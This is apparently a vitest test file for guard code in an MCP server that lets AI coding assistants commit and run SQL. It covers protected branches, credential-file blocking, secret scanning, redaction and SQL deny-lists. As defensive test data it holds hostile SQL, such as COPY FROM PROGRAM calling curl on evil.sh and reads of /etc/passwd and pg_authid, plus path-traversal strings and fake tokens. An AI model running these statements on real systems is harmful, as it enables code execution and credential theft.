import { beforeEach, describe, expect, it } from "vitest";
import { assertBranchAllowed, assertValidBranchName, matchGlob, protectedPatterns } from "@/lib/guards/branches";
import { assertPathAllowed, isAllowedEnvExample } from "@/lib/guards/paths";
import { assertNoSecrets, findSecretsInContent } from "@/lib/guards/secrets";
import { redactSecrets, redactString } from "@/lib/guards/redact";
import { assertSqlAllowed, isDestructive, splitStatements } from "@/lib/guards/sql";
import { ToolError } from "@/lib/mcp/errors";
import { aiWorkspaceWarnings } from "@/lib/github/commit";
import { applyBranchPrefix, normaliseAiName, resolveIdentity, sanitiseAiSlug } from "@/lib/mcp/identity";

beforeEach(() => {
  for (const k of ["PROTECTED_BRANCHES", "BRANCH_PREFIX", "AI_NAME_OVERRIDE", "AI_WORKSPACE_DIR",
                   "MCP_AUTH_SECRET", "DASHBOARD_PASSWORD", "GITHUB_TOKEN", "KODEX_VERCEL_TOKEN",
                   "KODEX_VERCEL_PROTECTION_BYPASS", "STAGING_DB_URL"]) {
    delete process.env[k];
  }
});

/* ───────────────────────────── branch protection ─────────────────────────── */

describe("branch protection", () => {
  const PROTECTED = [
    "main", "MAIN", "Main", "master", "production", "prod", "develop", "dev",
    "staging", "release", "stable", "trunk", "default",
    "release/1.0", "releases/next", "hotfix/urgent", "v1.2.3",
  ];

  for (const b of PROTECTED) {
    it(`refuses "${b}"`, () => {
      expect(() => assertBranchAllowed(b)).toThrow(ToolError);
      try {
        assertBranchAllowed(b);
      } catch (e) {
        expect((e as ToolError).code).toBe("PROTECTED_BRANCH");
      }
    });
  }

  const ALLOWED = ["claude/add-billing", "gemini/fix-auth", "cursor/x", "preview/thing", "feature-42", "ai/scratch"];
  for (const b of ALLOWED) {
    it(`allows "${b}"`, () => {
      expect(assertBranchAllowed(b)).toBe(b);
    });
  }

  it("refuses the repo's real default branch even when unusual", () => {
    expect(() => assertBranchAllowed("mainline", "mainline")).toThrow(ToolError);
  });

  it("merges PROTECTED_BRANCHES with the built-ins and can never shrink the list", () => {
    process.env.PROTECTED_BRANCHES = "sandbox";
    expect(protectedPatterns()).toContain("main");
    expect(protectedPatterns()).toContain("sandbox");
    expect(() => assertBranchAllowed("sandbox")).toThrow(ToolError);
    expect(() => assertBranchAllowed("main")).toThrow(ToolError);
  });

  it("a prefix is never an exemption: the deny-list runs on the final name", () => {
    const identity = resolveIdentity("claude");
    expect(() => assertBranchAllowed(applyBranchPrefix("main", identity))).not.toThrow();
    expect(applyBranchPrefix("main", identity)).toBe("claude/main");
    // ...but a bare protected name still cannot get through.
    expect(() => assertBranchAllowed("main")).toThrow(ToolError);
  });

  it("an ai_name cannot traverse out of its namespace", () => {
    expect(sanitiseAiSlug("../../main")).toBe("main");
    // The sanitiser removes the traversal; the deny-list removes the target.
    const identity = resolveIdentity("../../main");
    expect(identity.name).toBe("main");
    expect(() => assertBranchAllowed(applyBranchPrefix("x", identity))).not.toThrow();
    expect(() => assertBranchAllowed("main")).toThrow(ToolError);
  });

  it("rejects git-illegal names", () => {
    for (const bad of ["a b", "a..b", "-lead", "/lead", "trail/", "a//b", "x.lock", "a~b", "a^b", "a:b", "a?b", "a*b", "a[b"]) {
      expect(() => assertValidBranchName(bad), bad).toThrow(ToolError);
    }
  });

  it("matchGlob handles the release/* family", () => {
    expect(matchGlob("release/1.0", "release/*")).toBe(true);
    expect(matchGlob("releasenotes", "release/*")).toBe(false);
    expect(matchGlob("v1.2.3", "v*.*.*")).toBe(true);
  });
});

/* ──────────────────────── .env blocking + carve-out ──────────────────────── */

describe("path guards: .env blocking with .env.example allowed", () => {
  const BLOCKED = [
    ".env", ".env.local", ".env.production", ".env.production.local",
    ".env.development", ".env.development.local", ".env.test", ".env.staging",
    "apps/web/.env", "packages/api/.env.local",
    "key.pem", "certs/server.key", "id_rsa", ".ssh/id_ed25519",
    ".npmrc", "credentials.json", "config/service-account-prod.json",
    "secrets.yaml", "secrets.json", ".aws/config",
  ];
  for (const p of BLOCKED) {
    it(`blocks "${p}"`, () => {
      expect(() => assertPathAllowed(p), p).toThrow(ToolError);
    });
  }

  const ALLOWED = [".env.example", ".env.sample", ".env.template", ".env.example.local", "apps/web/.env.example"];
  for (const p of ALLOWED) {
    it(`allows "${p}"`, () => {
      expect(isAllowedEnvExample(p), p).toBe(true);
      expect(assertPathAllowed(p), p).toBe(p);
    });
  }

  it("blocks path traversal and absolute paths", () => {
    for (const p of ["../outside.ts", "/etc/passwd", "a/../../b.ts"]) {
      expect(() => assertPathAllowed(p), p).toThrow(ToolError);
    }
  });

  it("blocks ignored directories but never the ai/ workspace", () => {
    expect(() => assertPathAllowed("node_modules/pkg/index.js")).toThrow(ToolError);
    expect(() => assertPathAllowed(".next/server/page.js")).toThrow(ToolError);
    expect(assertPathAllowed("ai/claude/handoff.md")).toBe("ai/claude/handoff.md");
    expect(assertPathAllowed("ai/gemini/db/0001_init.sql")).toBe("ai/gemini/db/0001_init.sql");
    expect(assertPathAllowed("supabase/migrations/0001_init.sql")).toBe("supabase/migrations/0001_init.sql");
  });

  it("write-blocks lockfiles and CI definitions but allows reading them", () => {
    expect(assertPathAllowed("package-lock.json")).toBe("package-lock.json");
    expect(() => assertPathAllowed("package-lock.json", { forWrite: true })).toThrow(ToolError);
    expect(assertPathAllowed(".github/workflows/ci.yml")).toBe(".github/workflows/ci.yml");
    expect(() => assertPathAllowed(".github/workflows/ci.yml", { forWrite: true })).toThrow(ToolError);
  });
});

/* ───────────────────────── secret content scanning ───────────────────────── */

describe("secret content scanning", () => {
  const SECRETS: Array<[string, string]> = [
    ["AWS key", 'const k = "AKIAIOSFODNN7EXAMPLE";'],
    ["GitHub PAT", 'const t = "ghp_abcdefghijklmnopqrstuvwxyz0123456789";'],
    ["fine-grained PAT", `const t = "github_pat_${"A".repeat(60)}";`],
    ["Anthropic key", 'const k = "sk-ant-api03-abcdefghijklmnopqrstuvwxyz";'],
    ["private key", "-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIB\n-----END RSA PRIVATE KEY-----"],
    ["Supabase service_role JWT", `const k = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJyb2xlIjoic2VydmljZV9yb2xlIiwiaWF0IjoxfQ.abcdefghijklmno";`],
    ["Postgres URL with password", 'const u = "postgres://user:hunter2hunter2@db.example.com:5432/app";'],
    ["Slack token", 'const s = "xoxb-123456789012-abcdefghijkl";'],
  ];

  for (const [label, content] of SECRETS) {
    it(`refuses a commit containing a ${label}`, () => {
      expect(findSecretsInContent("lib/config.ts", content), label).not.toBeNull();
      expect(() => assertNoSecrets([{ path: "lib/config.ts", content }]), label).toThrow(ToolError);
    });
  }

  // The asymmetry that makes this guard usable: block the KEY, allow the FIX.
  const LEGITIMATE: Array<[string, string]> = [
    ["RLS grant", "CREATE POLICY p ON t FOR SELECT TO service_role USING (true);"],
    ["env reference", "const key = process.env.SUPABASE_SERVICE_ROLE_KEY;"],
    ["warning comment", "// never expose the service_role key to the browser"],
    ["grant to role", "GRANT SELECT ON public.orders TO service_role;"],
    ["placeholder", 'SUPABASE_SERVICE_ROLE_KEY=""'],
    ["short sk- string", 'const sk = "sk-test";'],
  ];

  for (const [label, content] of LEGITIMATE) {
    it(`allows a commit containing a ${label}`, () => {
      expect(findSecretsInContent("x.sql", content), label).toBeNull();
      expect(() => assertNoSecrets([{ path: "x.sql", content }]), label).not.toThrow();
    });
  }
});

/* ───────────────────────────── output redaction ──────────────────────────── */

describe("output redaction", () => {
  it("redacts configured secret VALUES by name", () => {
    process.env.GITHUB_TOKEN = "github_pat_11ABCDEFG0aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
    process.env.DASHBOARD_PASSWORD = "super-secret-dashboard-pw";
    const out = redactString(`token is ${process.env.GITHUB_TOKEN} pw is ${process.env.DASHBOARD_PASSWORD} ok`);
    expect(out).not.toContain(process.env.GITHUB_TOKEN);
    expect(out).not.toContain(process.env.DASHBOARD_PASSWORD);
    expect(out).toContain("[REDACTED:GITHUB_TOKEN]");
    expect(out).toContain("[REDACTED:DASHBOARD_PASSWORD]");
  });

  it("redacts token-shaped strings of unknown origin", () => {
    const samples = [
      "ghp_abcdefghijklmnopqrstuvwxyz0123456789",
      "AKIAIOSFODNN7EXAMPLE",
      "sk-ant-api03-abcdefghijklmnopqrstuvwxyz",
      "eyJhbGciOiJIUzI1NiJ9.eyJyb2xlIjoiYW5vbiIsImlhdCI6MX0.abcdefghijklmnop",
      "postgres://u:supersecretpassword@h:5432/db",
      "xoxb-123456789012-abcdefghijkl",
      "kodex_cs_0123456789abcdef0123456789abcdef",
      "kodex_oauth_v1.eyJ2IjoxfQ.abcdef123456",
    ];
    for (const s of samples) {
      expect(redactString(`log line ${s} end`), s).toContain("[REDACTED]");
    }
  });

  it("deep-redacts nested structures, which is where build logs live", () => {
    process.env.KODEX_VERCEL_TOKEN = "vercel_tok_abcdefghijklmnop";
    const payload = {
      log_excerpt: [`using ${process.env.KODEX_VERCEL_TOKEN}`, "ok"],
      nested: { deep: { value: "ghp_abcdefghijklmnopqrstuvwxyz0123456789" } },
    };
    const out = redactSecrets(payload);
    expect(JSON.stringify(out)).not.toContain("vercel_tok_abcdefghijklmnop");
    expect(JSON.stringify(out)).not.toContain("ghp_abcdefghijklmnopqrstuvwxyz");
  });
});

/* ──────────────────────────────── SQL guards ─────────────────────────────── */

describe("sql guards", () => {
  it("refuses the absolute deny-list in both modes", () => {
    for (const sql of [
      "DROP DATABASE app;",
      "DROP SCHEMA public CASCADE;",
      "ALTER SYSTEM SET x = 1;",
      "COPY t FROM PROGRAM 'curl evil.sh';",
      "SELECT pg_read_file('/etc/passwd');",
      "SELECT * FROM pg_authid;",
      "SELECT dblink_connect('x');",
    ]) {
      expect(() => assertSqlAllowed(sql), sql).toThrow(ToolError);
    }
  });

  it("refuses obfuscated spacing and comments", () => {
    expect(() => assertSqlAllowed("DROP   DATABASE app;")).toThrow(ToolError);
    expect(() => assertSqlAllowed("DROP /* hi */ DATABASE app;")).toThrow(ToolError);
  });

  it("refuses extensions outside the allow-list", () => {
    expect(() => assertSqlAllowed("CREATE EXTENSION http;")).toThrow(ToolError);
    expect(() => assertSqlAllowed("CREATE EXTENSION IF NOT EXISTS pgcrypto;")).not.toThrow();
  });

  it("splits statements without tearing dollar-quoted function bodies", () => {
    const sql = `
      CREATE FUNCTION f() RETURNS trigger AS $$
      BEGIN
        IF NEW.x IS NULL THEN RAISE EXCEPTION 'nope'; END IF;
        RETURN NEW;
      END;
      $$ LANGUAGE plpgsql;
      SELECT 1;
    `;
    const parts = splitStatements(sql);
    expect(parts).toHaveLength(2);
    expect(parts[0]).toContain("RAISE EXCEPTION");
    expect(parts[1]).toBe("SELECT 1");
  });

  it("handles tagged dollar quotes, escaped quotes and comments", () => {
    expect(splitStatements(`SELECT $tag$a;b$tag$; SELECT 2;`)).toHaveLength(2);
    expect(splitStatements(`SELECT 'it''s;fine'; SELECT 2;`)).toHaveLength(2);
    expect(splitStatements(`SELECT 1; -- a; comment\nSELECT 2;`)).toHaveLength(2);
  });

  it("flags destructive statements", () => {
    expect(isDestructive("DROP TABLE orders")).toBe(true);
    expect(isDestructive("TRUNCATE orders")).toBe(true);
    expect(isDestructive("DELETE FROM orders")).toBe(true);
    expect(isDestructive("DELETE FROM orders WHERE id = 1")).toBe(false);
    expect(isDestructive("ALTER TABLE orders DROP COLUMN x")).toBe(true);
    expect(isDestructive("SELECT * FROM orders")).toBe(false);
  });
});

/* ──────────────────── multi-AI identity + workspace convention ───────────── */

describe("AI identity", () => {
  it("normalises the common client names", () => {
    const cases: Array<[string, string]> = [
      ["claude-ai", "claude"], ["Claude", "claude"], ["claude-code", "claude"],
      ["Claude Desktop", "claude"], ["gemini-cli", "gemini"], ["Gemini CLI", "gemini"],
      ["Cursor", "cursor"], ["Visual Studio Code", "vscode"], ["vscode-mcp", "vscode"],
      ["Windsurf", "windsurf"], ["Zed", "zed"], ["mcp-inspector", "inspector"],
    ];
    for (const [input, expected] of cases) {
      expect(normaliseAiName(input), input).toBe(expected);
    }
  });

  it("falls back to 'ai' for an unusable name", () => {
    expect(resolveIdentity(undefined).name).toBe("ai");
    expect(resolveIdentity("").name).toBe("ai");
    expect(resolveIdentity("!!").name).toBe("ai");
  });

  it("reads clientInfo from the per-request _meta envelope", () => {
    const ctx = {
      mcpReq: { envelope: { "io.modelcontextprotocol/clientInfo": { name: "gemini-cli" } } },
    };
    expect(resolveIdentity(undefined, ctx).name).toBe("gemini");
  });

  it("honours AI_NAME_OVERRIDE over clientInfo, and an argument over both", () => {
    process.env.AI_NAME_OVERRIDE = "cursor";
    const ctx = { mcpReq: { envelope: { "io.modelcontextprotocol/clientInfo": { name: "claude" } } } };
    expect(resolveIdentity(undefined, ctx).name).toBe("cursor");
    expect(resolveIdentity("zed", ctx).name).toBe("zed");
  });

  it("derives the workspace layout from the identity", () => {
    const id = resolveIdentity("claude");
    expect(id.workspace).toBe("ai/claude/");
    expect(id.handoff).toBe("ai/claude/handoff.md");
    expect(id.dbDir).toBe("ai/claude/db/");
    expect(id.branchPrefix).toBe("claude/");
  });

  it("BRANCH_PREFIX forces one fixed prefix for every assistant", () => {
    process.env.BRANCH_PREFIX = "preview/";
    expect(resolveIdentity("claude").branchPrefix).toBe("preview/");
    expect(applyBranchPrefix("x", resolveIdentity("gemini"))).toBe("preview/x");
  });

  it("respects a name that already carries a prefix", () => {
    const id = resolveIdentity("claude");
    expect(applyBranchPrefix("add-billing", id)).toBe("claude/add-billing");
    expect(applyBranchPrefix("feature/x", id)).toBe("feature/x");
    expect(applyBranchPrefix("refs/heads/claude/y", id)).toBe("claude/y");
  });
});

describe("ai/ workspace convention (warnings, not walls)", () => {
  it("warns about a second note file in your own workspace", () => {
    const w = aiWorkspaceWarnings([{ path: "ai/claude/NOTES.md" }], "claude", "ai");
    expect(w).toHaveLength(1);
    expect(w[0]).toContain("ONE rolling ai/claude/handoff.md");
  });

  it("does not warn about handoff.md itself or about migrations", () => {
    expect(aiWorkspaceWarnings([{ path: "ai/claude/handoff.md" }], "claude", "ai")).toHaveLength(0);
    expect(aiWorkspaceWarnings([{ path: "ai/claude/db/20261211_x.sql" }], "claude", "ai")).toHaveLength(0);
  });

  it("warns, but does not block, writing into another assistant's workspace", () => {
    const w = aiWorkspaceWarnings([{ path: "ai/gemini/handoff.md" }], "claude", "ai");
    expect(w).toHaveLength(1);
    expect(w[0]).toContain("another assistant's workspace");
  });

  it("ignores files outside the workspace root entirely", () => {
    expect(aiWorkspaceWarnings([{ path: "app/page.tsx" }, { path: "README.md" }], "claude", "ai")).toHaveLength(0);
  });
});

/* ───────── bare protected names are refused, not silently prefixed ───────── */

describe("bare protected names", () => {
  it("flags a bare protected name before prefixing rescues it", async () => {
    const { isBareProtectedName } = await import("@/lib/mcp/identity");
    const { isProtectedBranch } = await import("@/lib/guards/branches");

    // A model asking for "main" means main. Turning that into "claude/main"
    // would answer a question it did not ask.
    for (const b of ["main", "master", "production", "develop", "staging"]) {
      expect(isBareProtectedName(b, isProtectedBranch), b).toBe(true);
    }
    for (const b of ["add-billing", "fix-auth", "claude/main", "preview/main"]) {
      expect(isBareProtectedName(b, isProtectedBranch), b).toBe(false);
    }
  });

  it("isProtectedBranch mirrors assertBranchAllowed without throwing", async () => {
    const { isProtectedBranch } = await import("@/lib/guards/branches");
    expect(isProtectedBranch("main")).toBe(true);
    expect(isProtectedBranch("release/2.0")).toBe(true);
    expect(isProtectedBranch("claude/add-billing")).toBe(false);
    expect(isProtectedBranch("mainline", "mainline")).toBe(true);
  });
});
